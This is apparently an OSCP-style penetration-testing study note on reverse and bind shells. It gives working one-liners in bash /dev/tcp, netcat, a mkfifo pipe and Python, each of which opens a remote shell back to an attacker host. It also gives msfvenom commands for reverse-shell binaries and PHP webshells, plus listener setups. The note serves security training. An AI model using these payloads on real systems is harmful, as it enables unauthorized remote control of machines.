---
tags: [methodology]
---
# Reverse and Bind Shells

> How code execution becomes an interactive shell on your attacker box.
> Related: [[Foothold MOC]] · [[Shell Upgrade and TTY]] · [[Reverse Shell Cheatsheet]] · [[File Transfers]]

## Reverse vs bind — and why reverse wins
- **Reverse shell** — the *target* connects *out* to you. You run a listener; the payload dials home. **Default
  choice** because outbound is usually allowed even when inbound is firewalled.
- **Bind shell** — the *target* listens; *you* connect *in*. Only works if the target's inbound port is
  reachable (often blocked by firewalls/NAT). Use when outbound from the target is blocked but inbound isn't,
  or when you can't run a listener.

```
REVERSE:  attacker (nc -lvnp 443)  ◄──────connect──────  target (payload)
BIND:     attacker  ──────connect──────►  target (nc -lvnp 4444 -e /bin/sh)
```

## The reverse-shell workflow (memorise this rhythm)
1. **Pick LHOST/LPORT.** `LHOST` = your VPN IP (`ip a` → `tun0`). `LPORT` = 443 or 80 (commonly allowed
   outbound). Set `export LHOST=10.10.14.5 LPORT=443`.
2. **Start the listener first**: `nc -lvnp 443` (or `rlwrap nc -lvnp 443` for arrow-key history, or pwncat).
3. **Deliver the payload** via your code-exec vector (webshell, command injection, exploit).
4. **Catch** the connection, then **immediately** stabilise. → [[Shell Upgrade and TTY]]

## Choosing a payload (match it to the target)
Whatever interpreters exist on the box. Full copy-paste list → [[Reverse Shell Cheatsheet]]. The essentials:

**Linux — bash (most common):**
```bash
bash -i >& /dev/tcp/LHOST/443 0>&1
# In a web param, URL-encode and wrap:
bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1'
```
**Any Unix with nc:**
```bash
nc LHOST 443 -e /bin/bash                       # if -e supported
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST 443 >/tmp/f   # if not
```
**Python (everywhere):**
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("LHOST",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'
```
**Windows — PowerShell** (base64 it to survive quoting):
```powershell
powershell -e <base64>     # see msfvenom / nishang Invoke-PowerShellTcp
```

## msfvenom — generate payloads (binaries/webshells) without using MSF console
Generating a payload with msfvenom is **not** "using Metasploit" in the exam sense — the restriction is on the
MSF *exploit/handler* framework on multiple targets. msfvenom for a standalone payload is generally fine, but
you can catch it with plain `nc`. Know your platform:
```bash
# Linux ELF:
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f elf -o shell
# Windows EXE:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f exe -o shell.exe
# PHP webshell:
msfvenom -p php/reverse_php LHOST=$LHOST LPORT=443 -f raw -o shell.php
# ASPX / WAR / etc: change -p and -f accordingly
```
`-e`/encoders and `-b` bad-char lists exist but you rarely need them on OSCP; add them for buffer-overflow work.

## Better listeners
- **`rlwrap nc -lvnp 443`** — arrow keys / history in the caught shell.
- **`pwncat-cs -lp 443`** — auto-stabilises the PTY, has upload/download built in. Great quality of life.
- **`nc -lvnp 443`** — always available, the baseline.

## Common failures  #rabbit-hole
- **Wrong LHOST** — using your NAT IP instead of the `tun0` VPN IP. The shell dials a place it can't reach.
- **Firewalled LPORT** — try 443/80/53; some boxes only allow those outbound.
- **Bad quoting/encoding** in a web param — URL-encode `&`, `>`, spaces; wrap in `bash -c '...'`.
- **No `bash`/`python`** on the target — fall back to `nc`, `perl`, `php`, `mkfifo`. → [[Reverse Shell Cheatsheet]]
- **Shell dies on Ctrl-C** — you didn't stabilise. → [[Shell Upgrade and TTY]]
